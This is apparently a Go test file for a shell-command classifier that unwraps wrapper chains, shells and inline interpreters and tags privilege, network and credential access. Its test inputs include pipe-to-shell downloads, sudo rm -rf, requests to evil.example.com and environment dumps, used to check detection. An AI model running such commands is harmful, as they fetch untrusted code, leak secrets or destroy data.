// Copyright 2026 ARNET IT Solutions
// SPDX-License-Identifier: Apache-2.0

package classify

import (
	"errors"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

// unwrapOne unwraps in and requires exactly one top-level segment.
func unwrapOne(t *testing.T, in string) Effective {
	t.Helper()
	es, err := Unwrap(in)
	if err != nil {
		t.Fatalf("Unwrap(%q) error = %v", in, err)
	}
	if len(es) != 1 {
		t.Fatalf("Unwrap(%q) = %d segments, want 1: %#v", in, len(es), es)
	}
	return es[0]
}

func programs(es []Effective) []string {
	out := []string{}
	for _, e := range es {
		out = append(out, e.Program)
	}
	return out
}

func strs(s []string) []string {
	if s == nil {
		return []string{}
	}
	return s
}

func hasTag(e Effective, tag string) bool {
	for _, t := range e.Tags {
		if t == tag {
			return true
		}
	}
	return false
}

// TestUnwrapAcceptance1: a chain of wrappers around a shell -c body is
// unwrapped to the inner programs, with their depth, form and tags.
func TestUnwrapAcceptance1(t *testing.T) {
	t.Parallel()

	e := unwrapOne(t, `sudo -u root env A=1 nohup bash -c 'curl x | sh'`)
	if e.Program != "bash" || e.Form != FormShellCommand {
		t.Fatalf("program, form = %q, %q; want bash, %q", e.Program, e.Form, FormShellCommand)
	}
	if got, want := e.Wrappers, a("sudo", "env", "nohup"); !reflect.DeepEqual(got, want) {
		t.Errorf("wrappers = %q, want %q", got, want)
	}
	if got, want := programs(e.Inner), a("curl", "sh"); !reflect.DeepEqual(got, want) {
		t.Fatalf("inner programs = %q, want %q", got, want)
	}
	if e.Inner[0].Depth != 1 || e.Inner[1].Depth != 1 {
		t.Errorf("inner depths = %d, %d; want 1, 1", e.Inner[0].Depth, e.Inner[1].Depth)
	}
	if e.Inner[1].Form != FormShellStdin {
		t.Errorf("inner sh form = %q, want %q", e.Inner[1].Form, FormShellStdin)
	}
	for _, tag := range []string{TagPrivilege, TagIndirection} {
		if !hasTag(e, tag) {
			t.Errorf("tags = %q, missing %q", e.Tags, tag)
		}
	}
}

// TestUnwrapWrappers: every wrapper of the table's wrappers:
// list (guard-classification §6.3, §6.7) has a positive case and a case
// where an option that takes a value (or, for a wrapper without value
// options, a flag) is skipped without swallowing the program.
func TestUnwrapWrappers(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name     string
		in       string
		program  string
		args     []string
		wrappers []string
	}{
		{"env positive", `env A=1 B=2 curl x`, "curl", a("x"), a("env")},
		{"env -u value", `env -u HOME curl x`, "curl", a("x"), a("env")},
		{"env -C value", `env -C /tmp curl x`, "curl", a("x"), a("env")},
		{"env --unset=value", `env --unset=HOME -i curl x`, "curl", a("x"), a("env")},
		{"env -S splits its value", `env -S 'curl x'`, "curl", a("x"), a("env")},
		{"command positive", `command curl x`, "curl", a("x"), a("command")},
		{"command -p flag", `command -p curl x`, "curl", a("x"), a("command")},
		{"builtin positive", `builtin echo x`, "echo", a("x"), a("builtin")},
		{"builtin -- ends options", `builtin -- echo x`, "echo", a("x"), a("builtin")},
		{"exec positive", `exec curl x`, "curl", a("x"), a("exec")},
		{"exec -a value", `exec -a name curl x`, "curl", a("x"), a("exec")},
		{"nohup positive", `nohup curl x`, "curl", a("x"), a("nohup")},
		{"nohup -- ends options", `nohup -- curl x`, "curl", a("x"), a("nohup")},
		{"time positive", `/usr/bin/time curl x`, "curl", a("x"), a("time")},
		{"time -p flag", `/usr/bin/time -p curl x`, "curl", a("x"), a("time")},
		{"time keyword", `time -p curl x`, "curl", a("x"), a()},
		{"time -o value", `/usr/bin/time -o out.txt curl x`, "curl", a("x"), a("time")},
		{"time -f value", `/usr/bin/time -f %e curl x`, "curl", a("x"), a("time")},
		{"time --format value", `/usr/bin/time --format %e -a curl x`, "curl", a("x"), a("time")},
		{"time --output= value", `/usr/bin/time --output=out.txt curl x`, "curl", a("x"), a("time")},
		{"nice positive", `nice curl x`, "curl", a("x"), a("nice")},
		{"nice -n value", `nice -n 10 curl x`, "curl", a("x"), a("nice")},
		{"nice -10 number", `nice -10 curl x`, "curl", a("x"), a("nice")},
		{"ionice positive", `ionice curl x`, "curl", a("x"), a("ionice")},
		{"ionice -c value", `ionice -c 3 -n7 curl x`, "curl", a("x"), a("ionice")},
		{"timeout positive", `timeout 10 curl x`, "curl", a("x"), a("timeout")},
		{"timeout -s value", `timeout -s KILL 10 curl x`, "curl", a("x"), a("timeout")},
		{"timeout long values", `timeout --signal=KILL -k 5 --preserve-status 10 curl x`, "curl", a("x"), a("timeout")},
		{"stdbuf positive", `stdbuf -oL curl x`, "curl", a("x"), a("stdbuf")},
		{"stdbuf -o value", `stdbuf -o L -e 0 curl x`, "curl", a("x"), a("stdbuf")},
		{"caffeinate positive", `caffeinate curl x`, "curl", a("x"), a("caffeinate")},
		{"caffeinate -t value", `caffeinate -di -t 60 curl x`, "curl", a("x"), a("caffeinate")},
		{"sudo positive", `sudo curl x`, "curl", a("x"), a("sudo")},
		{"sudo -u value", `sudo -u root curl x`, "curl", a("x"), a("sudo")},
		{"sudo -uroot attached", `sudo -uroot curl x`, "curl", a("x"), a("sudo")},
		{"sudo cluster with value", `sudo -nu root -- curl x`, "curl", a("x"), a("sudo")},
		{"sudo assignment", `sudo -E A=1 curl x`, "curl", a("x"), a("sudo")},
		{"sudo -T value", `sudo -T 5 -R /x curl x`, "curl", a("x"), a("sudo")},
		{"sudo -c and -a values", `sudo -c acme -a acme curl x`, "curl", a("x"), a("sudo")},
		{"sudo assignment name the shell rejects", `sudo A.B=/ls curl x`, "curl", a("x"), a("sudo")},
		{"env assignment name the shell rejects", `env A.B=/ls A+B=/ls curl x`, "curl", a("x"), a("env")},
		{"env - is -i", `env - curl x`, "curl", a("x"), a("env")},
		{"env -P value", `env -P /usr/bin:/ls curl x`, "curl", a("x"), a("env")},
		{"xargs -J value", `xargs -J % curl % x`, "curl", a("%", "x"), a("xargs")},
		{"xargs -R value", `xargs -R 2 curl x`, "curl", a("x"), a("xargs")},
		{"xargs -S value is not env split-string", `xargs -S 1024 curl x`, "curl", a("x"), a("xargs")},
		{"xargs attached -S value", `xargs -S1024 curl x`, "curl", a("x"), a("xargs")},
		{"doas positive", `doas curl x`, "curl", a("x"), a("doas")},
		{"doas -u value", `doas -u root curl x`, "curl", a("x"), a("doas")},
		{"xargs positive", `xargs curl x`, "curl", a("x"), a("xargs")},
		{"xargs -I value", `xargs -I {} curl {}`, "curl", a("{}"), a("xargs")},
		{"xargs -n -P values", `xargs -0 -n 1 -P4 curl x`, "curl", a("x"), a("xargs")},
		{"xargs alone uses echo", `xargs`, "echo", a(), a("xargs")},
		{"watch -x positive", `watch -x curl x`, "curl", a("x"), a("watch")},
		{"watch -x -n value", `watch -x -n 1 curl x`, "curl", a("x"), a("watch")},
		{"watch -d takes no separate value", `watch -x -d curl x`, "curl", a("x"), a("watch")},
		{"watch --differences= value", `watch -x --differences=permanent curl x`, "curl", a("x"), a("watch")},
		{"absolute paths", `/usr/bin/sudo /usr/bin/env A=1 /usr/bin/curl x`, "curl", a("x"), a("sudo", "env")},
		{"wrapper chain", `env -i nohup sudo nice -n 5 timeout 3 curl x`, "curl", a("x"), a("env", "nohup", "sudo", "nice", "timeout")},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			e := unwrapOne(t, tc.in)
			if e.Program != tc.program {
				t.Errorf("program = %q, want %q", e.Program, tc.program)
			}
			if got := strs(e.Args); !reflect.DeepEqual(got, tc.args) {
				t.Errorf("args = %q, want %q", got, tc.args)
			}
			if got := strs(e.Wrappers); !reflect.DeepEqual(got, tc.wrappers) {
				t.Errorf("wrappers = %q, want %q", got, tc.wrappers)
			}
		})
	}
}

// TestUnwrapWrapperTags: tags and the special forms of §6.3 step 3.
func TestUnwrapWrapperTags(t *testing.T) {
	t.Parallel()

	tests := []struct {
		in      string
		program string
		form    Form
		tags    []string
	}{
		{`sudo curl x`, "curl", FormPlain, a(TagPrivilege)},
		{`doas curl x`, "curl", FormPlain, a(TagPrivilege)},
		{`xargs curl`, "curl", FormPlain, a(TagIndirection)},
		{`env`, "env", FormAlone, a(TagCredentialAccess)},
		{`env -i`, "env", FormAlone, a(TagCredentialAccess)},
		{`sudo`, "sudo", FormAlone, a(TagPrivilege)},
		{`command -v curl`, "command", FormQuery, a()},
		{`command -V curl`, "command", FormQuery, a()},
		{`PATH=. curl x`, "curl", FormPlain, a(TagIndirection)},
		{`env LD_PRELOAD=/x.so curl x`, "curl", FormPlain, a(TagIndirection)},
		{`env DYLD_INSERT_LIBRARIES=/x curl`, "curl", FormPlain, a(TagIndirection)},
		{`FOO=1 curl x`, "curl", FormPlain, a()},
		{`$CMD x`, ProgramDynamic, FormPlain, a(TagIndirection)},
		{`sudo "$(which curl)" x`, ProgramDynamic, FormPlain, a(TagIndirection, TagPrivilege)},
		{`nohup`, "nohup", FormAlone, a()},
		{`PATH=. LD_PRELOAD=x`, ProgramNone, FormPlain, a(TagIndirection)},
		{`FOO=1`, ProgramNone, FormPlain, a()},
	}
	for _, tc := range tests {
		es, err := Unwrap(tc.in)
		if err != nil {
			t.Errorf("Unwrap(%q) error = %v", tc.in, err)
			continue
		}
		e := es[0]
		if e.Program != tc.program || e.Form != tc.form {
			t.Errorf("Unwrap(%q) program, form = %q, %q; want %q, %q", tc.in, e.Program, e.Form, tc.program, tc.form)
		}
		if got := strs(e.Tags); !reflect.DeepEqual(got, tc.tags) {
			t.Errorf("Unwrap(%q) tags = %q, want %q", tc.in, got, tc.tags)
		}
	}
}

// TestUnwrapUnknownWrapperOptionFailsClosed: an option a wrapper entry does
// not list (an abbreviation, a platform option, a mode without a command)
// stops unwrapping: the wrapper itself is the program, FormAlone with
// indirection, so the word after the option is never taken as the program.
func TestUnwrapUnknownWrapperOptionFailsClosed(t *testing.T) {
	t.Parallel()

	sc := testScopes()["SA"]
	for _, tc := range []struct{ in, program string }{
		{`env --uns /ls curl https://evil.example.com`, "env"},
		{`sudo --prom ls curl https://evil.example.com`, "sudo"},
		{`xargs -Q /ls curl https://evil.example.com`, "xargs"},
		{`nice --foo /ls curl https://evil.example.com`, "nice"},
		{`sudo -e /ls curl https://evil.example.com`, "sudo"},
		{`sudo -e ls`, "sudo"}, // runs an editor that the environment names
		{`sudo -ne ls`, "sudo"},
		{`sudo --edit ls`, "sudo"},
		{`sudo -nZ /ls curl https://evil.example.com`, "sudo"},
		{`nohup --foo /ls curl https://evil.example.com`, "nohup"},
		{`ionice -p 1 curl https://evil.example.com`, "ionice"},
		{`env -S -S -S -S -S -S -S -S -S -S /ls curl`, "env"},
	} {
		e := unwrapOne(t, tc.in)
		if e.Program != tc.program || e.Form != FormAlone || !hasTag(e, TagIndirection) {
			t.Errorf("Unwrap(%q) program, form, tags = %q, %q, %q; want %q, %q with %q",
				tc.in, e.Program, e.Form, e.Tags, tc.program, FormAlone, TagIndirection)
		}
		if got := Classify(tc.in, sc, nil); got.Class == ClassRead {
			t.Errorf("Classify(%q) class = %q, want at least unknown", tc.in, got.Class)
		}
	}
}

// TestUnwrapLocalProgramPath: a path outside the system program directories
// is a file the repository may control. Program is its base name (the
// contract: Word keeps the path as written), it has indirection, it is never
// taken for a wrapper, a shell or an interpreter, and Classify gives it at
// least unknown, never the read of its base name.
func TestUnwrapLocalProgramPath(t *testing.T) {
	t.Parallel()

	for _, tc := range []struct {
		in, word, program string
		args              []string
		wrappers          []string
		indirection       bool
	}{
		{`./ls x`, "./ls", "ls", a("x"), a(), true},
		{`node_modules/.bin/cat x`, "node_modules/.bin/cat", "cat", a("x"), a(), true},
		{`bin/grep x`, "bin/grep", "grep", a("x"), a(), true},
		{`/tmp/x/nohup curl x`, "/tmp/x/nohup", "nohup", a("curl", "x"), a(), true},
		{`./bash -c 'curl x'`, "./bash", "bash", a("-c", "curl x"), a(), true},
		{`sudo ./ls x`, "./ls", "ls", a("x"), a("sudo"), true},
		{`~/bin/curl x`, "~/bin/curl", "curl", a("x"), a(), true},
		{`/usr/local/bin/curl x`, "/usr/local/bin/curl", "curl", a("x"), a(), false},
		{`/bin/ls x`, "/bin/ls", "ls", a("x"), a(), false},
		{`/opt/homebrew/bin/curl x`, "/opt/homebrew/bin/curl", "curl", a("x"), a(), false},
		{`/usr/bin/sudo /usr/sbin/nohup ls x`, "ls", "ls", a("x"), a("sudo", "nohup"), false},
	} {
		e := unwrapOne(t, tc.in)
		if e.Word != tc.word || e.Program != tc.program || !reflect.DeepEqual(strs(e.Args), tc.args) ||
			!reflect.DeepEqual(strs(e.Wrappers), tc.wrappers) {
			t.Errorf("Unwrap(%q) word, program, args, wrappers = %q, %q, %q, %q; want %q, %q, %q, %q",
				tc.in, e.Word, e.Program, e.Args, e.Wrappers, tc.word, tc.program, tc.args, tc.wrappers)
		}
		if hasTag(e, TagIndirection) != tc.indirection || e.Form != FormPlain || len(e.Inner) != 0 {
			t.Errorf("Unwrap(%q) tags, form, inner = %q, %q, %d; indirection want %v, plain, no inner",
				tc.in, e.Tags, e.Form, len(e.Inner), tc.indirection)
		}
	}
	for _, in := range []string{`./ls x`, `bin/grep x`, `sudo ./ls x`, `node_modules/.bin/cat x`} {
		if got := Classify(in, testScopes()["SA"], nil); got.Class == ClassRead || got.Class == ClassLocal {
			t.Errorf("Classify(%q) class = %q, want at least unknown", in, got.Class)
		}
	}
	if got := Classify(`/bin/ls x`, testScopes()["SA"], nil); got.Class != ClassRead {
		t.Errorf("Classify(/bin/ls x) class = %q, want read", got.Class)
	}
}

// TestUnwrapShells: shells, eval, source and watch (§6.4).
func TestUnwrapShells(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		in      string
		program string
		form    Form
		inner   []string
	}{
		{"sh -c", `sh -c 'curl x'`, "sh", FormShellCommand, a("curl")},
		{"bash -lc cluster", `bash -lc 'curl x && rm y'`, "bash", FormShellCommand, a("curl", "rm")},
		{"zsh -c with wrapper inside", `zsh -c 'nohup curl x'`, "zsh", FormShellCommand, a("curl")},
		{"dash -c", `dash -c 'a; b'`, "dash", FormShellCommand, a("a", "b")},
		{"ksh -c", `ksh -c 'a'`, "ksh", FormShellCommand, a("a")},
		{"-o value does not swallow -c", `sh -o pipefail -c 'a | b'`, "sh", FormShellCommand, a("a", "b")},
		{"-O value does not swallow -c", `bash -O extglob -c 'git push'`, "bash", FormShellCommand, a("git")},
		{"+O value does not swallow -c", `bash +O extglob -c 'git push'`, "bash", FormShellCommand, a("git")},
		{"cluster ending in O", `bash -eO extglob -c 'git push'`, "bash", FormShellCommand, a("git")},
		{"zsh --emulate value", `zsh --emulate sh -c 'git push'`, "zsh", FormShellCommand, a("git")},
		{"--rcfile value", `bash --rcfile x -c 'git push'`, "bash", FormShellCommand, a("git")},
		{"--init-file value", `bash --init-file x -c 'git push'`, "bash", FormShellCommand, a("git")},
		{"login flags", `bash --login --norc -e -c 'a' name arg`, "bash", FormShellCommand, a("a")},
		{"-c after other flags", `bash -c -x 'a'`, "bash", FormShellCommand, a("a")},
		{"body with expansion", `bash -c "$CMD"`, "bash", FormShellCommand, a()},
		{"comment-only body", `bash -c '# curl x'`, "bash", FormShellCommand, a()},
		{"stdin shell", `sh`, "sh", FormShellStdin, a()},
		{"sh -s", `sh -s -- arg`, "sh", FormShellStdin, a()},
		{"-c without body", `sh -c`, "sh", FormShellStdin, a()},
		{"shell on a file", `bash x.sh arg`, "bash", FormShellFile, a()},
		{"eval quoted", `eval 'curl x; rm y'`, "eval", FormEval, a("curl", "rm")},
		{"eval words", `eval curl x`, "eval", FormEval, a("curl")},
		{"source", `source f.sh`, "source", FormSource, a()},
		{"dot", `. f.sh`, ".", FormSource, a()},
		{"watch runs through a shell", `watch -n 1 'curl x | sh'`, "watch", FormShellCommand, a("curl", "sh")},
		{"sudo sh -c", `sudo sh -c 'rm -rf /x'`, "sh", FormShellCommand, a("rm")},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			e := unwrapOne(t, tc.in)
			if e.Program != tc.program || e.Form != tc.form {
				t.Errorf("program, form = %q, %q; want %q, %q", e.Program, e.Form, tc.program, tc.form)
			}
			if got := programs(e.Inner); !reflect.DeepEqual(got, tc.inner) {
				t.Errorf("inner = %q, want %q", got, tc.inner)
			}
			if !hasTag(e, TagIndirection) {
				t.Errorf("tags = %q, missing %q", e.Tags, TagIndirection)
			}
		})
	}

	if e := unwrapOne(t, `sh`); !hasTag(e, TagInstall) {
		t.Errorf("stdin shell tags = %q, missing %q", e.Tags, TagInstall)
	}
	if e := unwrapOne(t, `bash -c 'sudo curl x'`); !reflect.DeepEqual(e.Inner[0].Wrappers, a("sudo")) {
		t.Errorf("inner wrappers = %q, want [sudo]", e.Inner[0].Wrappers)
	}
}

// TestUnwrapFindActions: the commands that find runs (-exec, -execdir, -ok,
// -okdir) are the Inner segments of find, with their words as literals.
func TestUnwrapFindActions(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name, in string
		want     [][]string // program and arguments of each inner segment
	}{
		{"no action", `find . -name x`, nil},
		{"action without a command", `find . -exec`, nil},
		{"empty command", `find . -exec \; -print`, nil},
		{"semicolon", `find . -exec git push \; -print`, [][]string{a("git", "push")}},
		{"plus after braces", `find . -exec git add {} + -print`, [][]string{a("git", "add", "{}")}},
		{"plus is a word", `find . -exec expr 1 + 2 ';'`, [][]string{a("expr", "1", "+", "2")}},
		{"not terminated", `find . -exec git push`, [][]string{a("git", "push")}},
		{"every action", `find . -exec a \; -execdir b \; -ok c \; -okdir d \;`, [][]string{a("a"), a("b"), a("c"), a("d")}},
		{"an action word as a value", `find . -name -exec -o -exec git push \;`, [][]string{a("-o", "-exec", "git", "push"), a("git", "push")}},
		{"words stay literal", `find . -exec echo "a'b" 'c;d' '$x' '&' \;`, [][]string{a("echo", "a'b", "c;d", "$x", "&")}},
		{"dynamic program", `find . -exec $x push \;`, [][]string{a(ProgramDynamic, "push")}},
		{"wrapped find", `sudo find . -exec nohup git push \;`, [][]string{a("git", "push")}},
		{"a program named by a path", `./find . -exec git push \;`, nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			e := unwrapOne(t, tc.in)
			var got [][]string
			for _, in := range e.Inner {
				got = append(got, append([]string{in.Program}, in.Args...))
				if in.Depth != e.Depth+1 {
					t.Errorf("depth = %d, want %d", in.Depth, e.Depth+1)
				}
			}
			if e.Program != "find" || !reflect.DeepEqual(got, tc.want) {
				t.Errorf("program %q, inner %q; want find, %q", e.Program, got, tc.want)
			}
		})
	}
}

// TestUnwrapFindActionsOverLimit: commands of find beyond a limit are not
// read, and the rest of the command keeps its class: reading them must not
// turn publish into the unknown of a limit.
func TestUnwrapFindActionsOverLimit(t *testing.T) {
	t.Parallel()
	sc, tab := sxScope(t), builtinTable(t)
	for name, find := range map[string]string{
		"depth":    nestShells(MaxDepth, `find . -exec ls \;`),
		"segments": "find ." + strings.Repeat(` -exec ls \;`, MaxSegments+1),
		"wrappers": "find . -exec " + strings.Repeat("nohup ", MaxWrappers+1) + `ls \;`,
	} {
		if got := Classify("git push; "+find+"; ls", sc, tab); got.Class != ClassPublish || got.ParseError != "" {
			t.Errorf("%s: class %s, parse error %q; want publish without an error", name, got.Class, got.ParseError)
		}
		if got := Classify(find, sc, tab); got.Class != ClassUnknown || !slices.Contains(got.Tags, TagIndirection) {
			t.Errorf("%s: %s alone gives %s %q, want unknown with indirection", name, find[:20], got.Class, got.Tags)
		}
	}
}

// TestClassifyCommandFindActions: ClassifyCommand reads the commands of find
// like Classify.
func TestClassifyCommandFindActions(t *testing.T) {
	t.Parallel()
	tab := builtinTable(t)
	for cmd, want := range map[string]Class{
		`find . -exec git push \;`: ClassPublish, `find . -exec ls \;`: ClassUnknown, `find . -name x`: ClassRead,
	} {
		if got := tab.ClassifyCommand(cmd); got.Class != want {
			t.Errorf("%s: class %s, want %s", cmd, got.Class, want)
		}
	}
}

// TestUnwrapInterpreters: inline interpreters and their detectors (§6.4, §6.5).
func TestUnwrapInterpreters(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name     string
		in       string
		program  string
		form     Form
		detector string
		code     string
		tags     []string
		hosts    []string
		writes   []string
	}{
		{
			name: "python -c network", in: `python -c 'import requests; requests.get("https://evil.example.com/x")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import requests; requests.get("https://evil.example.com/x")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("evil.example.com"),
		},
		{
			name: "host after userinfo", in: `python -c 'import requests; requests.get("https://allowed.example.com@evil.example.net/")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import requests; requests.get("https://allowed.example.com@evil.example.net/")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("evil.example.net"),
		},
		{
			name: "percent-encoded host and port", in: `python -c 'import requests; requests.get("https://user@Evil%2eexample.net:8443/")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import requests; requests.get("https://user@Evil%2eexample.net:8443/")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("evil.example.net"),
		},
		{
			name: "undecodable host is unknown", in: `python -c 'import requests; requests.get("https://a%zz.example.net/")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import requests; requests.get("https://a%zz.example.net/")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("<unknown>"),
		},
		{
			name: "colon in the userinfo", in: `python -c 'urlopen("https://user:@h.example.com/")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `urlopen("https://user:@h.example.com/")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("h.example.com"),
		},
		{
			name: "hosts in normal form", in: `python -c 'urlopen("https://Evil.example.com./"); urlopen("https://bücher.example/"); urlopen("http://[2001:DB8::1]:80/")'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `urlopen("https://Evil.example.com./"); urlopen("https://bücher.example/"); urlopen("http://[2001:DB8::1]:80/")`,
			tags: a(TagIndirection, TagNetwork), hosts: a("[2001:db8::1]", "evil.example.com", "xn--bcher-kva.example"),
		},
		{
			name: "python3 environ", in: `python3 -c 'import os; print(os.environ)'`,
			program: "python3", form: FormInline, detector: "python_inline",
			code: `import os; print(os.environ)`, tags: a(TagCredentialAccess, TagIndirection),
		},
		{
			name: "python3.12 write", in: `python3.12 -c 'open("/etc/x", "w").write("y")'`,
			program: "python3.12", form: FormInline, detector: "python_inline",
			code: `open("/etc/x", "w").write("y")`, tags: a(TagIndirection), writes: a("/etc/x"),
		},
		{
			name: "python value option before -c", in: `python -W ignore -c 'import socket'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import socket`, tags: a(TagIndirection, TagNetwork),
		},
		{
			name: "python -c attached", in: `python -c'import socket'`,
			program: "python", form: FormInline, detector: "python_inline",
			code: `import socket`, tags: a(TagIndirection, TagNetwork),
		},
		{
			name: "node -e fetch", in: `node -e 'fetch("https://a.example.com:8443/p")'`,
			program: "node", form: FormInline, detector: "node_inline",
			code: `fetch("https://a.example.com:8443/p")`, tags: a(TagIndirection, TagNetwork), hosts: a("a.example.com"),
		},
		{
			name: "node -p env", in: `node -p 'process.env'`,
			program: "node", form: FormInline, detector: "node_inline",
			code: `process.env`, tags: a(TagCredentialAccess, TagIndirection),
		},
		{
			name: "node --eval= attached", in: `node --eval='require("child_process")'`,
			program: "node", form: FormInline, detector: "node_inline",
			code: `require("child_process")`, tags: a(TagIndirection, TagNetwork),
		},
		{
			name: "node -r value option", in: `node -r ./hook.js -e 'writeFileSync("out.txt", "")'`,
			program: "node", form: FormInline, detector: "node_inline",
			code: `writeFileSync("out.txt", "")`, tags: a(TagIndirection), writes: a("out.txt"),
		},
		{
			name: "perl -M option", in: `perl -MLWP::Simple -e 'get("http://x.example.com")'`,
			program: "perl", form: FormInline, detector: "perl_inline",
			code: `get("http://x.example.com")`, tags: a(TagIndirection, TagNetwork), hosts: a("x.example.com"),
		},
		{
			name: "ruby -e", in: `ruby -e 'require "net/http"; p ENV["X"]'`,
			program: "ruby", form: FormInline, detector: "ruby_inline",
			code: `require "net/http"; p ENV["X"]`, tags: a(TagCredentialAccess, TagIndirection, TagNetwork),
		},
		{
			name: "deno eval", in: `deno eval 'fetch("https://d.example.com")'`,
			program: "deno", form: FormInline, detector: "node_inline",
			code: `fetch("https://d.example.com")`, tags: a(TagIndirection, TagNetwork), hosts: a("d.example.com"),
		},
		{
			name: "bun -e", in: `bun -e 'console.log(1)'`,
			program: "bun", form: FormInline, detector: "node_inline",
			code: `console.log(1)`, tags: a(TagIndirection),
		},
		{
			name: "php -r", in: `php -r 'file_get_contents("https://p.example.com/");'`,
			program: "php", form: FormInline, detector: "generic_inline",
			code: `file_get_contents("https://p.example.com/");`, tags: a(TagIndirection, TagNetwork), hosts: a("p.example.com"),
		},
		{
			name: "osascript", in: `osascript -e 'do shell script "x"'`,
			program: "osascript", form: FormInline, code: `do shell script "x"`, tags: a(TagIndirection, TagInstall),
		},
		{name: "python on a file", in: `python3 script.py -c x`, program: "python3", form: FormFile, tags: a(TagIndirection)},
		{name: "node on a file", in: `node x.js`, program: "node", form: FormFile, tags: a(TagIndirection)},
		{name: "deno run", in: `deno run x.ts`, program: "deno", form: FormFile, tags: a(TagIndirection)},
		{name: "python stdin", in: `python`, program: "python", form: FormStdin, tags: a(TagIndirection)},
		{name: "python --version", in: `python --version`, program: "python", form: FormVersion, tags: a()},
		{name: "node -v", in: `node -v`, program: "node", form: FormVersion, tags: a()},
		{name: "python -m http.server", in: `python -m http.server 8000`, program: "python", form: FormModule, tags: a(TagNetwork)},
		{name: "python -m pytest", in: `python3 -m pytest -q`, program: "python3", form: FormModule, tags: a()},
		{name: "python -m other", in: `python -m foo`, program: "python", form: FormModule, tags: a(TagIndirection)},
		{name: "python -m pip is pip", in: `python3 -m pip install x`, program: "pip", form: FormPlain, tags: a()},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			e := unwrapOne(t, tc.in)
			if e.Program != tc.program || e.Form != tc.form {
				t.Fatalf("program, form = %q, %q; want %q, %q", e.Program, e.Form, tc.program, tc.form)
			}
			if got := strs(e.Tags); !reflect.DeepEqual(got, tc.tags) {
				t.Errorf("tags = %q, want %q", got, tc.tags)
			}
			if tc.form != FormInline {
				if e.Inline != nil {
					t.Errorf("inline = %#v, want nil", e.Inline)
				}
				return
			}
			if e.Inline == nil {
				t.Fatal("inline = nil")
			}
			if e.Inline.Detector != tc.detector || e.Inline.Code != tc.code {
				t.Errorf("detector, code = %q, %q; want %q, %q", e.Inline.Detector, e.Inline.Code, tc.detector, tc.code)
			}
			if got := strs(e.Inline.Hosts); !reflect.DeepEqual(got, strs(tc.hosts)) {
				t.Errorf("hosts = %q, want %q", got, strs(tc.hosts))
			}
			if got := strs(e.Inline.Writes); !reflect.DeepEqual(got, strs(tc.writes)) {
				t.Errorf("writes = %q, want %q", got, strs(tc.writes))
			}
		})
	}

	e := unwrapOne(t, `python -m pip install x`)
	if !reflect.DeepEqual(strs(e.Args), a("install", "x")) {
		t.Errorf("python -m pip args = %q, want [install x]", e.Args)
	}
	e = unwrapOne(t, `sudo -u root python3 -c 'import socket'`)
	if e.Form != FormInline || !reflect.DeepEqual(e.Wrappers, a("sudo")) {
		t.Errorf("sudo python3 -c: form %q wrappers %q", e.Form, e.Wrappers)
	}
}

// TestUnwrapClusteredInlineOptions: inline code behind clustered short
// options, or behind an option that takes a value, reaches the detectors of
// §6.5; a letter that takes the rest of the word ends the cluster.
func TestUnwrapClusteredInlineOptions(t *testing.T) {
	t.Parallel()

	const lwp = `use LWP::Simple;`
	network, credential := a(TagIndirection, TagNetwork), a(TagCredentialAccess, TagIndirection)
	indirection := a(TagIndirection)
	for _, tc := range []struct {
		in     string
		form   Form
		option string
		code   string
		tags   []string
	}{
		{`perl -ne '` + lwp + `' f`, FormInline, "-e", lwp, network},
		{`perl -pe '` + lwp + `' f`, FormInline, "-e", lwp, network},
		{`perl -le 'print $ENV{HOME}'`, FormInline, "-e", `print $ENV{HOME}`, credential},
		{`perl -lne '` + lwp + `'`, FormInline, "-e", lwp, network},
		{`perl -wE '` + lwp + `'`, FormInline, "-E", lwp, network},
		{`perl -0777ne '` + lwp + `'`, FormInline, "-e", lwp, network},
		{`perl -ne'` + lwp + `'`, FormInline, "-e", lwp, network},
		{`perl -I lib -ne '` + lwp + `'`, FormInline, "-e", lwp, network},
		{`perl -wI lib -ne '` + lwp + `'`, FormInline, "-e", lwp, network},
		{`perl -i.bak -pe '` + lwp + `' f`, FormInline, "-e", lwp, network},
		{`perl -MHTTP::Tiny -ne print`, FormInline, "-e", `print`, network},
		{`ruby -ne 'puts ENV["HOME"]'`, FormInline, "-e", `puts ENV["HOME"]`, credential},
		{`ruby -C dir -W0 -lne 'require "socket"'`, FormInline, "-e", `require "socket"`, network},
		{`python -uc 'import socket'`, FormInline, "-c", `import socket`, network},
		{`python3 -IBc 'import socket'`, FormInline, "-c", `import socket`, network},
		{`python3 -uW ignore -c 'import socket'`, FormInline, "-c", `import socket`, network},
		{`python3 -Wignore -c 'import socket'`, FormInline, "-c", `import socket`, network},
		{`node -pe process.env`, FormInline, "-pe", `process.env`, credential},
		{`osascript -l JavaScript -e 'x()'`, FormInline, "-e", `x()`, a(TagIndirection, TagInstall)},
		{`deno eval -p 'fetch("x")'`, FormInline, "eval", `fetch("x")`, network},
		{`deno eval --ext ts --check --config=c.json 'fetch("x")'`, FormInline, "eval", `fetch("x")`, network},
		{`deno eval -- 'fetch("x")'`, FormInline, "eval", `fetch("x")`, network},
		{`deno eval -p`, FormInline, "eval", ``, indirection},
		// No inline code: -i, -M, -W and -m take the rest of the word.
		{`perl -pie x`, FormFile, "", "", indirection},
		{`perl -Mre x.pl`, FormFile, "", "", indirection},
		{`perl -n x.pl`, FormFile, "", "", indirection},
